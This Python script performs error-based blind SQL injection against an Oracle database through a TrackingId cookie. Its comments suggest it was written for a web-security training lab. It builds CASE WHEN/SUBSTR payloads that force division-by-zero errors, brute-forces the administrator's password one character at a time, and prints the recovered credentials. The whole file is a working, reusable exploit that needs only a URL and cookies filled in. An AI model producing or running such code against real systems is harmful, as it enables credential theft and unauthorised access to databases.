import requests


# TARGET CONFIGURATION
# Edit only this section for each new lab/target

URL      = ""
SESSION  = ""
TRACKING = ""

# Password length (obtained via LENGTH() enumeration)
PASSWORD_LENGTH = 20

# Charset for brute-force enumeration
# Expand with uppercase/symbols if necessary: A-Z, !@#$%^&*
CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789"

# Oracle type:
# "status" → HTTP status code based (500 = true) — Error-based SQLi
# "text"   → Response body based                 — Boolean-based SQLi
ORACLE_TYPE = "status"
ORACLE_TEXT = "Welcome back"  # Only used when ORACLE_TYPE = "text"


TARGET_USER = "administrator"



def build_payload(tracking: str, position: int, char: str) -> str:
    """
    Constructs the SQLi payload for Oracle Error-based injection.
    Uses CASE WHEN to conditionally trigger a division-by-zero error.
    SUBSTR is used instead of SUBSTRING (Oracle syntax).
    """
    return (
        f"{tracking}'||(SELECT CASE WHEN SUBSTR(password,{position},1)='{char}' "
        f"THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='{TARGET_USER}')||'"
    )


def oracle(response: requests.Response) -> bool:
    """
    Evaluates the server response to determine if the injected
    condition evaluated to TRUE.

    Error-based  → HTTP 500 indicates a division-by-zero was triggered
    Boolean-based → presence of oracle text indicates a true condition
    """
    if ORACLE_TYPE == "status":
        return response.status_code == 500
    elif ORACLE_TYPE == "text":
        return ORACLE_TEXT in response.text
    return False


def extract_password() -> str:
    """
    Iterates over each character position of the target password,
    brute-forcing each position against the defined charset.
    Returns the extracted plaintext password.
    """
    password = ""

    for position in range(1, PASSWORD_LENGTH + 1):
        char_found = False

        for char in CHARSET:
            cookies = {
                "TrackingId": build_payload(TRACKING, position, char),
                "session": SESSION
            }

            response = requests.get(URL, cookies=cookies)

            if oracle(response):
                password += char
                print(f"[+] Position {position:02d}: '{char}' found → Current password: {password}")
                char_found = True
                break

        if not char_found:
            print(f"[-] Position {position:02d}: No matching character found. Check charset or payload.")

    return password


# ================================================================
# ENTRY POINT
# ================================================================
if __name__ == "__main__":
    print(f"[*] Starting blind SQLi extraction against '{TARGET_USER}'")
    print(f"[*] Target: {URL}")
    print(f"[*] Oracle type: {ORACLE_TYPE}")
    print(f"[*] Password length: {PASSWORD_LENGTH}\n")

    password = extract_password()

    print(f"\n[*] Extraction complete.")
    print(f"[*] Credentials → {TARGET_USER}:{password}")
# ================================================================